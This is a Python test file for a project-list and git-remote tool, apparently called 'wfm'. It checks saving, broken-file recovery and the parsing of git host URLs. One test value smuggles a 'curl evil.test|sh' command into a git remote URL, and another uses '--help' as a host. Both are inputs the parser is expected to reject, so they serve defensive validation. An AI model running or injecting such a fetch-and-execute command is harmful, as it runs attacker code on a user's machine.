"""The project list: what is saved, and how a remote's address names its git host."""

from __future__ import annotations

import genericpath
import os

import pytest

from wfm.core import paths, storage
from wfm.core.git import guess_host
from wfm.core.projects import ProjectList


def test_projects_survive_a_restart_and_removing_deletes_nothing_on_disk(app_home, project_folder):
    projects = ProjectList()
    proposed, is_trusted = projects.find_folder(str(project_folder))
    projects.trust(proposed.id)

    restarted = ProjectList()
    restarted.remove(proposed.id)

    assert not is_trusted
    assert [project.folder for project in ProjectList().all()] == []
    assert [project.folder for project in restarted.all()] == []
    assert project_folder.is_dir()


def test_a_broken_project_list_is_kept_aside_not_lost(app_home):
    folder = paths.projects_file().parent
    folder.mkdir(parents=True)
    for content in ("{ first", "{ second"):
        paths.projects_file().write_text(content, encoding="utf-8")
        projects = ProjectList()

        assert projects.all() == []
        assert projects.load_problem.file.read_text(encoding="utf-8") == content

    kept = {file.read_text(encoding="utf-8") for file in folder.glob("projects.json.broken*")}
    assert kept == {"{ first", "{ second"}


def test_a_project_list_that_cant_be_read_is_never_overwritten(app_home, project_folder, monkeypatch):
    def refuse(path):
        raise PermissionError(path)

    paths.projects_file().parent.mkdir(parents=True)
    paths.projects_file().write_text('{"projects": []}', encoding="utf-8")
    monkeypatch.setattr(storage, "HELD_FILE_DELAY_SECONDS", 0)
    monkeypatch.setattr(storage, "read_json", refuse)
    projects = ProjectList()
    proposed, _ = projects.find_folder(str(project_folder))

    with pytest.raises(OSError):
        projects.trust(proposed.id)

    assert projects.find_proposed(proposed.id)
    assert paths.projects_file().read_text(encoding="utf-8") == '{"projects": []}'


def test_a_project_folder_that_cant_be_opened_counts_as_missing(app_home, project_folder, monkeypatch):
    project, _ = ProjectList().find_folder(str(project_folder))

    def refuse(path, *arguments, **options):
        raise PermissionError(path)

    monkeypatch.setattr(os, "stat", refuse)
    monkeypatch.setattr(os.path, "isdir", genericpath.isdir)

    assert project.is_missing


@pytest.mark.parametrize("path_text", ["relative/folder", "", "C:\\does\\not\\exist", "/does/not/exist"])
def test_only_a_full_path_to_a_folder_can_be_proposed(app_home, path_text):
    with pytest.raises(NotADirectoryError):
        ProjectList().find_folder(path_text)


@pytest.mark.parametrize("url, server, host, unsupported", [
    ("https://github.com/acme/game.git", "github.com", "github", None),
    ("git@gitlab.com:acme/game.git", "gitlab.com", "gitlab", None),
    ("ssh://git@gitlab.example.com:2222/acme/game.git", "gitlab.example.com", "gitlab", None),
    ("https://acme@dev.azure.com/acme/game/_git/game", "dev.azure.com", "azure-devops", None),
    ("git@ssh.dev.azure.com:v3/acme/game/game", "ssh.dev.azure.com", "azure-devops", None),
    ("https://acme.visualstudio.com/game/_git/game", "acme.visualstudio.com", "azure-devops", None),
    ("ssh://git@ssh.github.com:443/acme/game.git", "github.com", "github", None),
    ("git@bitbucket.org:acme/game.git", "bitbucket.org", None, "Bitbucket"),
    ("https://git.example.com/acme/game.git", "git.example.com", None, None),
    (None, None, None, None),
    ("https://[github.com/acme/game", None, None, None),
    ("git@github.com;curl evil.test|sh:acme/game.git", None, None, None),
    ("git@--help:acme/game.git", None, None, None),
])
def test_the_remote_names_the_git_host(url, server, host, unsupported):
    guess = guess_host(url)

    assert (guess.server, guess.host, guess.unsupported_name) == (server, host, unsupported)
